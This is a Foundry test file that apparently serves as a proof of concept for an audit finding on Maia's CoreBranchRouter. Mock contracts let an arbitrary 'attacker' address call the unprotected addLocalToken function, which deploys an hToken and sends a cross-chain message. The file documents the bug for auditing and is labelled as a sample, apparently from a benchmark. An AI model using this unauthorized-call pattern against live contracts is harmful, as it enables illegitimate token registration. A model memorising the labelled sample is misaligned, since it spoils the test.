// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2023-05-maia__H24
// Bug: CoreBranchRouter.addLocalToken is external with no access control.
// Test shows: any unauthorized caller can invoke addLocalToken() to deploy an hToken and trigger a cross-chain addLocalToken message.
pragma solidity ^0.8.18;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2023-05-maia/H24_BranchPort/CoreBranchRouter.sol";

contract MockUnderlying {
    string public name = "FakeToken";
    string public symbol = "FAKE";
}

contract MockHTokenFactory {
    uint256 public createdCount;
    address public lastToken;

    function createToken(string memory _name, string memory _symbol) external returns (ERC20hTokenBranch) {
        ERC20hTokenBranch token = new ERC20hTokenBranch(_name, _symbol, address(this));
        createdCount++;
        lastToken = address(token);
        return token;
    }
}

contract MockBranchBridgeAgent {
    address public bridgeAgentExecutorAddress = address(0xE1);
    uint256 public callOutCount;
    address public lastCaller;
    bytes public lastData;

    function performCallOut(address _recipient, bytes calldata _data, uint128, uint128) external payable {
        callOutCount++;
        lastCaller = _recipient;
        lastData = _data;
    }
}

contract CoreBranchRouter_poc is Test {
    CoreBranchRouter public router;
    MockHTokenFactory public factory;
    MockBranchBridgeAgent public bridgeAgent;
    MockUnderlying public fakeToken;

    address public attacker = address(0xBEEF);

    function setUp() public {
        factory = new MockHTokenFactory();
        bridgeAgent = new MockBranchBridgeAgent();
        fakeToken = new MockUnderlying();

        router = new CoreBranchRouter(address(factory), address(0x9999));
        router.initialize(address(bridgeAgent));
    }

    function test_addLocalToken_unauthorizedCallerCanRegisterToken() public {
        assertTrue(attacker != router.owner());
        assertEq(factory.createdCount(), 0);
        assertEq(bridgeAgent.callOutCount(), 0);

        vm.prank(attacker);
        router.addLocalToken(address(fakeToken));

        assertEq(factory.createdCount(), 1);
        assertEq(bridgeAgent.callOutCount(), 1);
        assertEq(bridgeAgent.lastCaller(), attacker);
        assertEq(bridgeAgent.lastData()[0], bytes1(0x02));
    }
}
